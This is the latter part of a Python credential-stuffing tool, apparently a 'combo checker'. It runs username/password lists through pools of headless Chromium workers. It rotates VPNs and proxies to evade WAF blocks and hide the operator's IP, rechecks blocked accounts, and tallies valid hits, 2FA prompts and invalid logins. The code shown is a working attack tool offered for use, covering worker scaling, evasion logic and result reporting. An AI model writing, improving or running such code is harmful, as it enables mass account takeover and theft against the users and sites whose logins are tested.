            await _close_cdp_browser(browser_slots[0]['browser'])
            browser_slots[0]['browser'] = None
        if cdp_per_worker and spawn_w > 1 and len(queue) >= 10 and not _is_http_cache_seed_fresh():
            await _prewarm_http_cache_seed(proxy_assignments[0] if PROXY_ENABLED else None)
        _PROXY_FAILS.clear()
        _PROXY_WAF_STREAK.clear()
        stats['total'] = len(queue)
        stats['start'] = time.time()
        for _sl in browser_slots:
            _sl['state']['born_ctx'] = stats['proxy_ctx']
            _sl['state']['born_chk'] = stats['checked']
        _PERF.reset()
        _PERF.configure_workers(min_w=min(2, start_w, spawn_w), start_w=start_w, max_w=spawn_w, auto_scale=bool(auto_workers))
        stats['workers_total'] = spawn_w
        stats['workers'] = _PERF.target_workers
        stats['proxy_label'] = (
            f"ufasproxy ({len(live_pool or [])} live)" if vpn_api_url
            else (f"{os.path.basename(PROXY_FILE)} ({len(live_pool or [])} live)" if PROXY_ENABLED else vpn_coord.label())
        )
        _TUI_ACTIVE = bool(_IS_TTY and (_TERM != 'dumb') and _COLOR_OK)
        if _TUI_ACTIVE:
            sys.stdout.write("\033[?1049h\033[?25l\033[2J\033[H")
            sys.stdout.flush()
            render_dashboard(force=True)
        _flush_status_json()

        if _pre_hb_task is not None and not _pre_hb_task.done():
            _pre_hb_task.cancel()
        async def _hb_run_vpn_rot(reason_tag: str):
            try:
                await vpn_coord.coordinate(reason_tag, vpn_coord.epoch, browser_state, stats)
            except RuntimeError:
                pass
        async def _tui_heartbeat():
            nonlocal _last_heal_info, _hb_rot_task
            while True:
                try:
                    await asyncio.sleep(2.0)
                    if _TUI_ACTIVE:
                        render_dashboard(force=True)
                    if _rotate_trig_path and os.path.exists(_rotate_trig_path):
                        try:
                            os.remove(_rotate_trig_path)
                        except OSError:
                            pass
                        _remote_rotate_flag[0] = True
                    if _remote_rotate_flag[0]:
                        if vpn_coord is not None and not vpn_coord.rotating:
                            _remote_rotate_flag[0] = False
                            if len(vpn_coord.ovpn_files) > 1 or vpn_coord.vpn_cmd:
                                if _hb_rot_task is None or _hb_rot_task.done():
                                    _hb_rot_task = asyncio.create_task(_hb_run_vpn_rot("remote:rotate"))
                        elif vpn_coord is None and (_VPNPOOL_CFG.get('api_lease_id') or _VPNPOOL_CFG.get('started')) and live_pool:
                            _remote_rotate_flag[0] = False
                            for _idx_px, _px in enumerate(list(live_pool)):
                                if _idx_px > 0 and (_idx_px % 4) == 0:
                                    await asyncio.sleep(0.25)
                                _maybe_rotate_vpnpool_slot(_px)
                    _flush_status_json()
                    if stats.get('status') != 'RUNNING' or combo_q.pending <= 0:
                        continue
                    if vpn_coord is not None and (vpn_coord.ovpn_failed or vpn_coord.rotating):
                        continue
                    _hw_now = _detect_vps_hw()
                    avail_mb = _hw_now.get('avail_mb', 0.0)
                    _ram_floor = 450.0 if _hw_now.get('no_swap') else 360.0
                    can_rot_vpn = vpn_coord is not None and (len(vpn_coord.ovpn_files) > 1 or bool(vpn_coord.vpn_cmd))
                    can_rot_proxy = bool(PROXY_ENABLED and live_pool and vpn_coord is None)
                    ctx_age = stats['checked'] - min(sl['state'].get('born_chk', 0) for sl in browser_slots)
                    any_recycling = any(sl['state'].get('recycling', False) for sl in browser_slots)
                    act, info = _PERF.decide_action(
                        avail_mb, (can_rot_vpn or can_rot_proxy), ctx_age, any_recycling,
                        ram_floor_mb=_ram_floor,
                        ctx_age_limit=(3000 if _METER_PROXY is not None else 0),
                    )
                    if act == 'NONE':
                        continue
                    _PERF.last_action_t = time.monotonic()
                    if act in ('SCALE_UP', 'SCALE_DOWN'):
                        new_w = int(info.get('new_w', _PERF.target_workers))
                        old_w = _PERF.target_workers
                        why = info.get('reason', f"{info.get('cur_r', 0.0):.1f}/s")
                        tag_n = f"{new_w}/{_PERF.max_workers}w {'+' if act == 'SCALE_UP' else '-'}"
                        await _PERF.set_target_workers(new_w, tag_n)
                        _last_heal_info = {'cause': act, 'action': f"{old_w}->{new_w}w ({why})", 'cur': round(float(info.get('cur_r', 0.0)), 2), 'peak': round(float(_PERF.session_peak), 2), 'at': time.time()}
                        msg = f"SMART {old_w}->{new_w}w ({why})"
                        _LIVE_LOGS.append(f" {c(CYAN)}*{W}  {c(CYAN)}{msg[:54]}{W}")
                        if not _TUI_ACTIVE:
                            p_out(f"  {c(CYAN)}[SMART] {msg}{W}")
                    elif act == 'RECYCLE_BROWSER':
                        _PERF.last_heal_t = time.monotonic()
                        _PERF.drop_since_t = 0.0
                        _PERF.pause_until_t = time.monotonic() + 28.0
                        h_cur, h_peak = info.get('cur_r', 0.0), info.get('peak_r', 0.0)
                        _last_heal_info = {'cause': info.get('reason', 'LOCK'), 'action': 'recycle_browser', 'cur': round(h_cur, 2), 'peak': round(h_peak, 2), 'at': time.time()}
                        _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}SMART HEAL: recycle browser ({h_cur:.2f} vs {h_peak:.2f}/s){W}")
                        if not _TUI_ACTIVE:
                            p_out(f"  {c(GOLD)}[SMART] {info.get('reason', 'LOCK')} -> recycle Chromium...{W}")
                        for _sl in browser_slots:
                            _sl['state']['force_recycle'] = True
                    elif act == 'ROTATE_VPN' and (can_rot_vpn or can_rot_proxy):
                        _PERF.last_heal_t = time.monotonic()
                        _PERF.drop_since_t = 0.0
                        h_tag = info.get('tag', 'SLOW')
                        _last_heal_info = {'cause': h_tag, 'action': ('rotate_vpn' if can_rot_vpn else 'rotate_proxy'), 'cur': round(float(info.get('cur_r', 0.0)), 2), 'peak': round(float(_PERF.session_peak), 2), 'at': time.time()}
                        if can_rot_vpn:
                            _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}SMART VPN: {info.get('reason', h_tag)} -> rotating VPN{W}")
                            if not _TUI_ACTIVE:
                                p_out(f"  {c(GOLD)}[SMART] {info.get('reason', h_tag)} -> rotating VPN...{W}")
                            if _hb_rot_task is None or _hb_rot_task.done():
                                _hb_rot_task = asyncio.create_task(_hb_run_vpn_rot(f"slow:{h_tag.lower()}"))
                        else:
                            _did_px_rot = _smart_rotate_proxy_pool(live_pool, browser_slots, reason=f"smart_{h_tag.lower()}")
                            _PERF.resume()
                            _PERF.pause_until_t = time.monotonic() + (28.0 if _did_px_rot else 15.0)
                            if _did_px_rot:
                                _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}SMART PROXY: {info.get('reason', h_tag)} -> rotating proxy{W}")
                                if not _TUI_ACTIVE:
                                    p_out(f"  {c(GOLD)}[SMART] {info.get('reason', h_tag)} -> rotating proxy...{W}")
                except asyncio.CancelledError:
                    raise
                except Exception as _hb_ex:
                    dbg(f"tui_heartbeat err: {_hb_ex}")
        _hb_task = asyncio.create_task(_tui_heartbeat())
        async def _batch_refill_feeder():
            while not combo_q.refill_eof and not (vpn_coord and vpn_coord.ovpn_failed) and not _VPNPOOL_CFG.get('api_lease_dead'):
                if combo_q.qsize() <= combo_q.low_wm:
                    if await _pull_batch_refill(_BATCH_REFILL_CB, combo_q, stats, _refill_lock, vpn_coord=vpn_coord, vpnpool_cfg=_VPNPOOL_CFG) < 0:
                        break
                    continue
                combo_q.low_evt.clear()
                if combo_q.qsize() <= combo_q.low_wm:
                    continue
                try:
                    await asyncio.wait_for(combo_q.low_evt.wait(), timeout=1.0)
                except asyncio.TimeoutError:
                    pass
        if _BATCH_REFILL_CB is not None:
            combo_q.low_wm = max(50, spawn_w * 8)
            _refill_task = asyncio.create_task(_batch_refill_feeder())
        _lookup_workers_n = min(24, max(8, NUM_CONTEXTS * 2)) if ((INFO_OK and dm) or _induk_lookup_cfg()[0]) else 4
        lookup_tasks = [
            asyncio.create_task(_valid_lookup_worker(valid_lookup_q, dm, wid=li, vpn_coord=vpn_coord))
            for li in range(_lookup_workers_n)
        ]

        # asyncio.Queue: thread-safe, avoids race conditions when multiple workers
        # pull combos concurrently (unlike a shared iterator/next()).
        for item in queue:
            combo_q.put_nowait(item)
        combos.clear()
        done_accounts.clear()
        queue.clear()

        acct_retries = {}
        err_retry_map: dict[str, tuple[str, str]] = {}

        # Worker wrapper: auto-restart if worker crashes before queue empties / 1k wave limit.
        async def worker_with_restart(wid: int, p_info, wave_limit: int = 0, wave_idx: int = 0, pass_err_map=None):
            MAX_CONSECUTIVE_FAILS = 10
            fail_count = 0
            b_idx = wid % max(1, len(browser_slots))
            b_slot = browser_slots[b_idx]
            w_is_metered = _is_metered_slot_url(p_info)
            if w_is_metered and p_info:
                w_pool = [p_info]
            elif _METER_PROXY is not None and live_pool:
                w_pool = [p for p in live_pool if not _is_metered_slot_url(p)] or ([p_info] if p_info else live_pool)
            else:
                w_pool = live_pool
            w_tabs = max(1, min(6, tabs_per_ctx)) if tabs_per_ctx else 1
            async def _ensure_slot(force_relaunch: bool = False, stale_browser=None):
                return await ensure_browser_slot(b_idx, force_relaunch=force_relaunch, stale_browser=stale_browser)
            while (combo_q.pending > 0 or not combo_q.refill_eof) and not (wave_limit and _checked_plus_pending() >= wave_limit) and not (vpn_coord and vpn_coord.ovpn_failed) and not _VPNPOOL_CFG.get('api_lease_dead'):
                started_at = time.time()
                checked_start = _checked_plus_pending()
                try:
                    cur_b = None if cdp_per_worker else await _ensure_slot(force_relaunch=(fail_count >= 6 and b_slot['state']['active'] == 0))
                    await run_worker(
                        wid, queue, combo_q, cur_b, dm, p_info, w_pool,
                        ensure_browser=_ensure_slot, browser_state=b_slot['state'],
                        acct_retries=acct_retries, wave_limit=wave_limit, wave_idx=wave_idx,
                        vpn_coord=vpn_coord, valid_lookup_q=valid_lookup_q,
                        tabs_per_ctx=w_tabs,
                        shared_browser=(((not cdp_per_worker) and len(browser_slots) < spawn_w) or w_tabs > 1),
                        err_retry_map=pass_err_map,
                        cdp_non_incognito=cdp_per_worker,
                    )
                    if (combo_q.pending <= 0 and combo_q.refill_eof) or (wave_limit and _checked_plus_pending() >= wave_limit) or (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                        break  # wave finished / all items processed
                    while combo_q.empty() and (combo_q.pending > 0 or not combo_q.refill_eof) and not (wave_limit and _checked_plus_pending() >= wave_limit) and not (vpn_coord and vpn_coord.ovpn_failed) and not _VPNPOOL_CFG.get('api_lease_dead'):
                        combo_q.low_evt.set()
                        await asyncio.sleep(0.25)
                    if (combo_q.pending <= 0 and combo_q.refill_eof) or (wave_limit and _checked_plus_pending() >= wave_limit) or (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                        break
                except asyncio.CancelledError:
                    raise  # propagate Ctrl+C
                except Exception as e:
                    if time.time() - started_at > 60 and _checked_plus_pending() > checked_start:
                        fail_count = 0  # reset counter only after sustained healthy forward progress
                    fail_count += 1
                    if fail_count > MAX_CONSECUTIVE_FAILS:
                        _PERF.mark_worker_dead(wid)
                        _LIVE_LOGS.append(f" {c(RED)}!{W}  {c(RED)}w{wid} stopped: {str(e)[:46]}{W}")
                        if not _TUI_ACTIVE:
                            p_out(f"{c(RED)}[!] w{wid} crashed {MAX_CONSECUTIVE_FAILS}x consecutively, stopped: {e}{W}")
                        break
                    if wave_limit and _checked_plus_pending() >= wave_limit:
                        break
                    if vpn_coord and vpn_coord.ovpn_failed or _VPNPOOL_CFG.get('api_lease_dead'):
                        break
                    wait = min(2 ** min(fail_count, 4), 16)  # exponential backoff max 16s
                    if fail_count in (1, 3, 6, 10):
                        _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}w{wid} #{fail_count}: {str(e)[:46]}{W}")
                    if not _TUI_ACTIVE:
                        p_out(f"{c(GOLD)}[!] w{wid} crashed #{fail_count}, restarting in {wait}s: {e}{W}")
                    await asyncio.sleep(wait)

        tasks = []
        exit_err = None
        try:
            wave_idx = 0
            err_retry_pass = 0
            prev_recheck_n = 0
            while (combo_q.pending > 0 or not combo_q.refill_eof) and not (vpn_coord and vpn_coord.ovpn_failed) and not _VPNPOOL_CFG.get('api_lease_dead'):
                _PROXY_FAILS.clear()
                _PROXY_WAF_STREAK.clear()
                _PROXY_LOAD.clear()
                _now_cd = time.monotonic()
                for _ck in [k for k, v in _VPNPOOL_CFG['cooldown'].items() if v <= _now_cd]:
                    _VPNPOOL_CFG['cooldown'].pop(_ck, None)
                checked_before = stats['checked']
                _hw_wave = _detect_vps_hw()
                _ram_pressured = bool(_hw_wave.get('avail_mb', 0) > 0 and _hw_wave.get('avail_mb', 0) < (520.0 if _hw_wave.get('no_swap') else 420.0))
                _eff_wave_every = 3000 if (_METER_PROXY is not None and not _ram_pressured) else WAVE_REFRESH_EVERY
                wave_limit = checked_before + _eff_wave_every
                num_workers = NUM_CONTEXTS if not combo_q.refill_eof else min(NUM_CONTEXTS, max(1, combo_q.pending))
                if num_workers < _PERF.max_workers:
                    _PERF.max_workers = num_workers
                    _PERF.min_workers = min(_PERF.min_workers, num_workers)
                    _PERF.target_workers = min(_PERF.target_workers, num_workers)
                if wave_idx > 0:
                    _PERF.dead_workers.clear()
                    _PERF.resume()
                stats['workers'] = min(_PERF.live_workers(), num_workers)
                stats['workers_total'] = num_workers
                stats['status'] = 'RUNNING'
                render_dashboard(force=True)

                tasks = []
                _pass_err_map = err_retry_map if err_retry_pass < 3 else None
                for i in range(num_workers):
                    _p_idx = i if (_METER_PROXY is not None) else ((i + wave_idx) % NUM_CONTEXTS)
                    p_info = proxy_assignments[_p_idx % NUM_CONTEXTS] if PROXY_ENABLED else None
                    tasks.append(asyncio.create_task(worker_with_restart(i, p_info, wave_limit=wave_limit, wave_idx=wave_idx, pass_err_map=_pass_err_map)))

                await asyncio.gather(*tasks)

                if not (vpn_coord and vpn_coord.ovpn_failed) and not _VPNPOOL_CFG.get('api_lease_dead'):
                    if not valid_lookup_q.empty() or stats.get('lookup_pending', 0) > 0:
                        _drain_to = min(300.0, max(90.0, stats.get('lookup_pending', 0) * 5.0))
                        try:
                            await asyncio.wait_for(valid_lookup_q.join(), timeout=_drain_to)
                        except asyncio.TimeoutError:
                            pass

                if (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                    aborted_on_errors = True
                    break
                if combo_q.pending <= 0:
                    _done_rc = load_done() if err_retry_map else set()
                    if _next_err_recheck_count(err_retry_map, _done_rc, err_retry_pass, prev_recheck_n, max_passes=3) > 0:
                        _rc_n = _prepare_err_recheck(err_retry_map, _done_rc, combo_q, acct_retries)
                        if _rc_n > 0:
                            prev_recheck_n = _rc_n
                            err_retry_pass += 1
                            wave_idx += 1
                            for _sl in browser_slots:
                                _sl['state']['force_recycle'] = True
                            _LIVE_LOGS.append(f" {c(CYAN)}*{W}  {c(CYAN)}File done: rechecking {_rc_n} error/WAF account(s)...{W}")
                            if not _TUI_ACTIVE:
                                p_out(f"\n{c(CYAN)}[*] File done — rechecking {_rc_n} error/WAF account(s)...{W}")
                            continue
                    if not combo_q.refill_eof and _BATCH_REFILL_CB is not None and not (vpn_coord and vpn_coord.ovpn_failed) and not _VPNPOOL_CFG.get('api_lease_dead'):
                        if await _pull_batch_refill(_BATCH_REFILL_CB, combo_q, stats, _refill_lock, vpn_coord=vpn_coord, vpnpool_cfg=_VPNPOOL_CFG) > 0:
                            err_retry_pass = 0
                            prev_recheck_n = 0
                            err_retry_map.clear()
                            wave_idx += 1
                            for _sl in browser_slots:
                                _sl['state']['force_recycle'] = False
                            continue
                    work_finished = True
                    break
                if stats['checked'] == checked_before or _checked_plus_pending() < wave_limit:
                    aborted_on_errors = True
                    break

                # ponytail: full clean wave restart every 1k accounts; keep _STATIC_CACHE and _TUNNEL_BLACKLIST
                wave_idx += 1
                stats['status'] = 'REFRESH'
                if _TUI_ACTIVE:
                    render_dashboard(force=True)
                else:
                    p_out(f"\n{c(CYAN)}[*] Full wave #{wave_idx} refresh ({stats['checked']:,} accounts): restarting all workers & Chromium...{W}")
                gc.collect()
                if not cdp_per_worker:
                    for _rw in range(3):
                        try:
                            await asyncio.gather(*(ensure_browser_slot(_si, force_relaunch=True, stale_browser=browser_slots[_si]['browser']) for _si in range(len(browser_slots))))
                            break
                        except Exception as r_ex:
                            if _rw == 2:
                                aborted_on_errors = True
                                if not _TUI_ACTIVE:
                                    p_out(f"{c(RED)}[!] Failed browser refresh wave #{wave_idx}: {r_ex}{W}")
                                break
                            await asyncio.sleep(10.0 * (_rw + 1))
                    if aborted_on_errors:
                        break
                for _sl in browser_slots:
                    _sl['state']['born_ctx'] = stats['proxy_ctx']
                    _sl['state']['born_chk'] = stats['checked']
                    _sl['state']['force_recycle'] = False
                    _sl['state']['active'] = 0
                    _sl['state']['recycling'] = False
                    _sl['state']['gate'].set()
                    _sl['state']['zero_evt'].set()
        except (KeyboardInterrupt, asyncio.CancelledError, SystemExit) as _ex:
            interrupted = True
            if isinstance(_ex, SystemExit):
                exit_err = _ex
                if _ex.code not in (0, None):
                    aborted_on_errors = True
            if _TUI_ACTIVE:
                _TUI_ACTIVE = False
                sys.stdout.write("\033[?1049l\033[?25h\n")
                sys.stdout.flush()
            p_out(f"\n{Y}[*] Stopping workers...{W}")
    finally:
        # Cancel tasks non-blocking and release gateway lease FIRST (before awaiting joins/browser teardown)
        # so SIGTERM/STOP frees VPN slots immediately instead of losing up to 5s+ and hitting SIGKILL timeout.
        for _t_bg in (_pre_hb_task, _hb_task, _api_hb_task, _hb_rot_task, _refill_task):
            if _t_bg is not None and not _t_bg.done():
                _t_bg.cancel()
        _rot_tasks = list(_VPNPOOL_CFG['tasks'])
        for _rt in _rot_tasks:
            if not _rt.done():
                _rt.cancel()
        _pending_w = [t for t in tasks if not t.done()]
        for t in _pending_w:
            t.cancel()
        _lid_rel = _VPNPOOL_CFG.get('api_lease_id', '')
        if _lid_rel:
            _url_rel = _VPNPOOL_CFG.get('api_url', '')
            _tok_rel = _VPNPOOL_CFG.get('api_token', '')
            if _url_rel:
                _rel_payload = {'lease_id': _lid_rel}
                _td_rel = _attach_meter_traffic(_rel_payload)
                try:
                    _rc_rel, _ = await _gw_api_call(_url_rel, _tok_rel, 'POST', '/release', _rel_payload, timeout_s=4.0)
                    if _rc_rel not in (200, 403, 404):
                        _rollback_meter_traffic(_td_rel)
                    if _rc_rel in (200, 404):
                        _VPNPOOL_CFG['api_lease_id'] = ''
                        _VPNPOOL_CFG['api_token'] = ''
                except BaseException:
                    _rollback_meter_traffic(_td_rel)
            else:
                _VPNPOOL_CFG['api_lease_id'] = ''
                _VPNPOOL_CFG['api_token'] = ''
            _VPNPOOL_CFG['proxy_urls'].clear()
            _LEASED_PROXIES_MEM.clear()
        if _METER_PROXY is not None:
            try:
                await _METER_PROXY.stop()
            except BaseException:
                pass
        if _PROXY_BRIDGE is not None:
            try:
                await _PROXY_BRIDGE.stop()
            except BaseException:
                pass
        if _pending_w:
            try:
                await asyncio.wait_for(asyncio.gather(*_pending_w, return_exceptions=True), timeout=2.0)
            except BaseException:
                pass
        tasks = []
        for _t_bg in (_pre_hb_task, _hb_task, _api_hb_task, _hb_rot_task, _refill_task):
            if _t_bg is not None:
                try:
                    await asyncio.wait_for(_t_bg, timeout=1.0)
                except BaseException:
                    pass
        if _rot_tasks:
            try:
                await asyncio.wait_for(asyncio.gather(*_rot_tasks, return_exceptions=True), timeout=1.0)
            except BaseException:
                pass
        if lookup_tasks:
            if (not valid_lookup_q.empty() or stats.get('lookup_pending', 0) > 0) and not (vpn_coord and vpn_coord.ovpn_failed):
                try:
                    await asyncio.wait_for(valid_lookup_q.join(), timeout=(2.0 if interrupted else 30.0))
                except BaseException:
                    pass
            for _lt in lookup_tasks:
                if not _lt.done():
                    _lt.cancel()
            try:
                await asyncio.wait_for(asyncio.gather(*lookup_tasks, return_exceptions=True), timeout=1.0)
            except BaseException:
                pass
            lookup_tasks = []
            while not valid_lookup_q.empty():
                try:
                    res_data, u, pw, dec_d = valid_lookup_q.get_nowait()
                except asyncio.QueueEmpty:
                    break
                stats['checked'] += 1
                try:
                    await handle_result('VALID', res_data, u, pw, dec_d, info_res=None)
                except Exception:
                    pass
                finally:
                    valid_lookup_q.task_done()
            stats['lookup_pending'] = 0
        if _CACHE_SAVE_TASK is not None and not _CACHE_SAVE_TASK.done():
            _CACHE_SAVE_TASK.cancel()
        if _CACHE_DIRTY:
            _save_static_cache()
        _ex_r = str(stats.get('exit_reason') or _VPNPOOL_CFG.get('exit_reason') or '')
        if _ex_r == 'quota_exceeded':
            stats['exit_reason'] = 'quota_exceeded'
            stats['status'] = 'QUOTA_EXCEEDED'
        elif _ex_r == 'promote_to_vpn':
            stats['exit_reason'] = 'promote_to_vpn'
            stats['status'] = 'PROMOTE_TO_VPN'
        else:
            stats['status'] = (
                'VPN_LEASE_LOST' if (aborted_on_errors and _VPNPOOL_CFG.get('api_lease_dead'))
                else ('ABORTED' if aborted_on_errors else ('STOPPED' if interrupted else ('DONE' if work_finished else 'ABORTED')))
            )
        _flush_status_json()
        _STATUS_FLUSH_CB = None
        _METER_PROXY = None
        _PROXY_BRIDGE = None
        if _TUI_ACTIVE:
            render_dashboard(force=True)
            _TUI_ACTIVE = False
            sys.stdout.write("\033[?1049l\033[?25h\n")
            sys.stdout.flush()
        _br_close_to = 1.5 if interrupted else 3.0
        _pw_stop_to = 1.2 if interrupted else 2.0
        _desc_pids = set()
        if os.name != 'nt':
            for _dp0 in (list(_driver_pids) + ([_driver_pid] if _driver_pid else [])):
                _desc_pids.update(_proc_descendants(_dp0))
        _open_browsers = [sl['browser'] for sl in browser_slots if sl.get('browser') is not None]
        if _open_browsers:
            try:
                await asyncio.wait_for(asyncio.gather(*(b.close() for b in _open_browsers), return_exceptions=True), timeout=_br_close_to)
            except BaseException:
                _kill_driver_tree()
        if _pw_instances:
            try:
                await asyncio.wait_for(asyncio.gather(*(_pwi.stop() for _pwi in list(_pw_instances)), return_exceptions=True), timeout=_pw_stop_to)
            except BaseException:
                _kill_driver_tree()
        _pw_instances.clear()
        _pw_instance = None
        if os.name != 'nt':
            for _dp in _desc_pids:
                try:
                    os.kill(_dp, signal.SIGKILL)
                except Exception:
                    pass
        with contextlib.suppress(BaseException):
            await _run_daemon_blocking(_kill_driver_tree, timeout_s=2.0)
        _driver_pid = None
        if _lookup_exec is not None:
            try:
                _lookup_exec.shutdown(wait=False, cancel_futures=True)
            except Exception:
                pass
            _lookup_exec = None
        for _ex_attr in ('_GW_API_EXEC', '_GW_CTRL_EXEC'):
            _ex_obj = globals().get(_ex_attr)
            if _ex_obj is not None:
                try:
                    _ex_obj.shutdown(wait=False, cancel_futures=True)
                except Exception:
                    pass
                globals()[_ex_attr] = None
        for _bt in list(_BG_TASKS):
            if not _bt.done():
                _bt.cancel()
        _BG_TASKS.clear()
        _VPNPOOL_CFG['started'] = False
        _VPNPOOL_CFG['sh'] = ''
        if multi_vpn_started and multi_vpn_sh:
            _sp = None
            try:
                _sp = await asyncio.create_subprocess_exec(
                    'bash', multi_vpn_sh, 'stop',
                    stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.DEVNULL,
                    start_new_session=(os.name != 'nt'),
                )
                await asyncio.wait_for(_sp.wait(), timeout=12.0)
            except BaseException:
                if _sp is not None and _sp.returncode is None:
                    _kill_pid_tree(_sp.pid)
        if vpn_coord is not None:
            vpn_coord.ovpn_started = False
            if vpn_coord._ovpn_proc is not None or vpn_coord.ovpn_files:
                try:
                    await vpn_coord.stop_ovpn()
                except BaseException:
                    _kill_ovpn_tree()
            try:
                await vpn_coord.restore_warp_if_needed()
            except BaseException:
                pass
        _release_instance_lock(_inst_lock)

    if exit_err is not None:
        raise exit_err
    if interrupted:
        return
    el = max(time.time() - stats['start'], 1)
    ck = stats['checked']
    _bn = _PERF.summary()
    _done_rows = [
        f" {c(WHITE)}{BD}TOTAL CHECKED{W} : {ck:,} accounts",
        f" {c(GREEN)}{BD}{S_OK} VALID HITS {W} : {stats['valid']:,}",
        f" {c(GOLD)}{BD}{S_STAR} 2FA / OTP  {W} : {stats['otp']:,}",
        f" {c(RED)}{BD}{S_ERR} INVALID    {W} : {stats['invalid']:,}",
        f" {c(GRAY)}{BD}! ERRORS     {W} : {stats['error']:,}",
        f" {c(CYAN)}SPEED / TIME {W} : {ck/el:.2f} acc/s  ({int(el)}s)",
        f" {c(GOLD)}PROXY QUOTA  {W} : {_fmt_bytes(stats['bytes_used'])} ({_fmt_bytes(int(stats['bytes_used']/max(ck,1)))}/acc)",
        f" {c(GRAY)}OUTPUT DIR   {W} : {shortpath(OUTPUT_DIR)}/",
    ]
    if _bn:
        _done_rows.append(f" {c(GOLD)}BOTTLENECK   {W} : {_bn}")
    _print_box("CHECK COMPLETE", _done_rows, bc=(GOLD if (aborted_on_errors or interrupted) else GREEN))
    if aborted_on_errors:
        if _VPNPOOL_CFG.get('api_lease_dead'):
            p_out(f"{c(RED)}[!] Stopped automatically: ufasproxy lease expired/disconnected (real IP protected, {combo_q.qsize():,} accounts remaining unchecked).{W}")
        elif vpn_coord and vpn_coord.ovpn_failed:
            p_out(f"{c(RED)}[!] Stopped automatically: all OpenVPN configs failed rotation (real IP protected, {combo_q.qsize():,} accounts remaining unchecked).{W}")
        else:
            p_out(f"{c(GOLD)}[!] Stopped early: workers stopped or refresh failed ({combo_q.qsize():,} accounts remaining unchecked).{W}")
    elif interrupted:
        p_out(f"{c(GOLD)}[!] Stopped by user ({combo_q.qsize():,} accounts remaining unchecked).{W}")

def main():
    global _ACTIVE_MAIN_LOOP, _ACTIVE_MAIN_TASK
    try:
        asyncio.run(async_main())
    except (KeyboardInterrupt, asyncio.CancelledError):
        p_out(f"\n{Y}Program stopped.{W}")
    finally:
        _ACTIVE_MAIN_LOOP = None
        _ACTIVE_MAIN_TASK = None
        _emergency_cleanup()

if __name__ == '__main__':
    main()
